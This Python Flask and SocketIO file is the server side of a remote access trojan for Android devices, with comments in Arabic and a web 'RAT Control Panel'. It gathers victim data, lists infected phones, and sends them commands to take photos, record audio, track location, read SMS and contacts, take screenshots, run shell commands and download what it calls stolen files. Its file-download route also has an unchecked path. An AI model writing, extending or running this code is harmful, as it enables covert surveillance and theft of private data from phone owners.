from flask import Flask, request, jsonify, send_file
from flask_socketio import SocketIO, emit
import json
import datetime
import os
import threading
import time

app = Flask(__name__)
app.config['SECRET_KEY'] = 'secret!'
socketio = SocketIO(app, cors_allowed_origins="*")

DATA_FILE = 'collected_data.json'
COMMANDS_FILE = 'commands.json'

# ===== متغيرات لتخزين الأجهزة المتصلة =====
connected_devices = {}
device_commands = {}

# ===== إنشاء الملفات =====
if not os.path.exists(DATA_FILE):
    with open(DATA_FILE, 'w') as f:
        json.dump([], f)

if not os.path.exists(COMMANDS_FILE):
    with open(COMMANDS_FILE, 'w') as f:
        json.dump({}, f)

# ===== نقاط نهاية HTTP (لجمع البيانات) =====
@app.route('/collect', methods=['POST', 'GET'])
def collect():
    if request.method == 'POST':
        data = request.json
        if data:
            data['timestamp'] = datetime.datetime.now().isoformat()
            data['ip'] = request.remote_addr
            
            with open(DATA_FILE, 'r') as f:
                all_data = json.load(f)
            all_data.append(data)
            with open(DATA_FILE, 'w') as f:
                json.dump(all_data, f, indent=2)
            
            print(f"[📥] Received from {request.remote_addr}")
            return 'OK', 200
        return 'No data', 400
    
    elif request.method == 'GET':
        with open(DATA_FILE, 'r') as f:
            all_data = json.load(f)
        return jsonify(all_data)

# ===== صفحة عرض البيانات =====
@app.route('/view')
def view_html():
    with open(DATA_FILE, 'r') as f:
        all_data = json.load(f)
    
    html = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>📊 RAT Control Panel</title>
        <style>
            body { font-family: monospace; background: #0D1117; color: #00FF88; padding: 20px; }
            .entry { background: #161B22; margin: 10px 0; padding: 15px; border-radius: 8px; border-left: 4px solid #58A6FF; }
            .device { color: #FFD700; font-weight: bold; }
            .data { color: #FFFFFF; }
            h1 { color: #58A6FF; }
            .count { color: #888; }
            .online { color: #00FF00; }
            .offline { color: #FF4444; }
            .cmd-box { background: #0D1117; padding: 10px; margin: 10px 0; border: 1px solid #58A6FF; }
            input, select, button { padding: 8px; margin: 5px; background: #161B22; color: #FFFFFF; border: 1px solid #333; border-radius: 4px; }
            button { background: #238636; cursor: pointer; }
            button:hover { background: #2EA043; }
        </style>
    </head>
    <body>
        <h1>📊 RAT Control Panel</h1>
        <p>Total entries: """ + str(len(all_data)) + """</p>
        <hr>
        <h2>📱 Connected Devices</h2>
        <div id="devices">
            <p>Loading...</p>
        </div>
        <hr>
        <h2>🎮 Send Command</h2>
        <div class="cmd-box">
            <select id="deviceSelect">
                <option value="">Select device</option>
            </select>
            <select id="commandSelect">
                <option value="camera">📸 Camera</option>
                <option value="record">🎙️ Record Audio</option>
                <option value="location">📍 Location</option>
                <option value="sms">💬 Read SMS</option>
                <option value="contacts">👤 Contacts</option>
                <option value="files">📁 List Files</option>
                <option value="apps">📱 Apps</option>
                <option value="shell">💻 Shell Command</option>
                <option value="screenshot">🖼️ Screenshot</option>
                <option value="kill">💀 Kill</option>
            </select>
            <input type="text" id="cmdInput" placeholder="Extra param (e.g., command for shell)" style="width:200px;">
            <button onclick="sendCommand()">🚀 Send</button>
        </div>
        <div id="result" style="color:#FFD700;"></div>
        <hr>
    """
    
    for entry in all_data[-10:]:  # آخر 10 إدخالات
        html += f"""
        <div class="entry">
            <div class="device">📱 {entry.get('device_model', 'Unknown')} | {entry.get('android_version', '')}</div>
            <div class="data"><pre>{json.dumps(entry, indent=2)}</pre></div>
        </div>
        """
    
    html += """
    <script src="https://cdn.socket.io/4.5.0/socket.io.min.js"></script>
    <script>
        const socket = io();
        let currentDevice = '';
        
        socket.on('connect', function() {
            console.log('Connected to server');
        });
        
        socket.on('device_connected', function(data) {
            updateDevices();
        });
        
        socket.on('device_disconnected', function(data) {
            updateDevices();
        });
        
        socket.on('command_result', function(data) {
            document.getElementById('result').innerHTML = '📥 Result: ' + data.result;
        });
        
        function updateDevices() {
            fetch('/devices')
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    let selectHtml = '<option value="">Select device</option>';
                    data.forEach(d => {
                        const status = d.online ? '🟢' : '🔴';
                        html += `<p>${status} ${d.device} - ${d.ip}</p>`;
                        selectHtml += `<option value="${d.id}">${d.device}</option>`;
                    });
                    document.getElementById('devices').innerHTML = html;
                    document.getElementById('deviceSelect').innerHTML = selectHtml;
                });
        }
        
        function sendCommand() {
            const device = document.getElementById('deviceSelect').value;
            const command = document.getElementById('commandSelect').value;
            const param = document.getElementById('cmdInput').value;
            
            if (!device) {
                alert('Select a device first!');
                return;
            }
            
            const data = {
                device: device,
                command: command,
                param: param
            };
            
            fetch('/send_command', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            })
            .then(r => r.json())
            .then(result => {
                document.getElementById('result').innerHTML = '✅ Command sent to ' + device;
                setTimeout(updateDevices, 1000);
            })
            .catch(e => {
                document.getElementById('result').innerHTML = '❌ Error: ' + e.message;
            });
        }
        
        // تحديث كل 5 ثوانٍ
        setInterval(updateDevices, 5000);
        updateDevices();
    </script>
    </body>
    </html>
    """
    return html

# ===== WebSocket Events =====
@socketio.on('connect')
def handle_connect():
    print(f"[🔗] Client connected: {request.sid}")
    # إرسال قائمة الأجهزة المتصلة
    emit('device_connected', {'sid': request.sid})

@socketio.on('disconnect')
def handle_disconnect():
    print(f"[🔌] Client disconnected: {request.sid}")
    # إزالة الجهاز من القائمة
    for device_id, data in list(connected_devices.items()):
        if data['sid'] == request.sid:
            del connected_devices[device_id]
            emit('device_disconnected', {'device': device_id}, broadcast=True)
            break

@socketio.on('register')
def handle_register(data):
    device_id = data.get('device', 'Unknown')
    connected_devices[device_id] = {
        'sid': request.sid,
        'ip': request.remote_addr,
        'online': True,
        'timestamp': datetime.datetime.now().isoformat()
    }
    print(f"[📱] Device registered: {device_id}")
    emit('device_connected', {'device': device_id, 'ip': request.remote_addr}, broadcast=True)

@socketio.on('command_result')
def handle_command_result(data):
    print(f"[📥] Command result: {data}")
    emit('command_result', data, broadcast=True)

# ===== إرسال الأوامر من صفحة الويب =====
@app.route('/devices')
def get_devices():
    devices = []
    for device_id, data in connected_devices.items():
        devices.append({
            'id': device_id,
            'device': device_id,
            'ip': data.get('ip', 'Unknown'),
            'online': data.get('online', False)
        })
    return jsonify(devices)

@app.route('/send_command', methods=['POST'])
def send_command():
    data = request.json
    device_id = data.get('device')
    command = data.get('command')
    param = data.get('param', '')
    
    if device_id not in connected_devices:
        return jsonify({'error': 'Device not connected'}), 404
    
    sid = connected_devices[device_id]['sid']
    
    # إرسال الأمر عبر WebSocket
    socketio.emit('command', {
        'action': command,
        'param': param
    }, room=sid)
    
    print(f"[🚀] Command sent to {device_id}: {command} {param}")
    return jsonify({'status': 'sent', 'device': device_id})

# ===== تنزيل الملفات المسروقة =====
@app.route('/download/<path:filename>')
def download_file(filename):
    # تأكد من أن الملف موجود
    return send_file(filename, as_attachment=True)

if __name__ == '__main__':
    print("""
    ╔══════════════════════════════════════════════════╗
    ║  🔴 RAT Server Started                         ║
    ║  📡 HTTP: http://0.0.0.0:5000                  ║
    ║  📡 WebSocket: ws://0.0.0.0:5000               ║
    ║  📊 Control Panel: /view                       ║
    ║                                                ║
    ║  🎯 Commands:                                  ║
    ║    camera, record, location, sms, contacts,    ║
    ║    files, apps, shell, screenshot, kill        ║
    ╚══════════════════════════════════════════════════╝
    """)
    socketio.run(app, host='0.0.0.0', port=5000, debug=True)